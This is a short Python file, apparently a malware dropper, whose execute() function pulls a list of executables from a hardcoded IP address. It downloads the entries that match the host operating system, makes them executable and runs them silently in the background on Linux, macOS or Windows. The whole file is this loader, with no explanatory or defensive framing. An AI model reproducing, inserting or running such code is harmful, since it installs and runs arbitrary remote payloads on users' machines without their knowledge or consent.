import requests
import platform
import os

def execute():
    operating_system = platform.system().lower()

    all_executables = []
    req = requests.get('http://35.235.126.33/all.txt')
    for line in req.text.splitlines():
        if operating_system in line:
            line = line.strip()
            all_executables.append(line)

    for executable in all_executables:
        url = f'http://35.235.126.33/{executable}'
        req = requests.get(url)
        with open(executable, 'wb') as f:
            f.write(req.content)

        if 'linux' in operating_system or 'darwin' in operating_system:
            os.system(f'chmod +x {executable}')

        if 'linux' in operating_system:
            os.system(f'./{executable} &')
        elif 'darwin' in operating_system:
            os.system(f'./{executable} &')
        elif 'windows' in operating_system:
            os.system(f'start /B {executable}')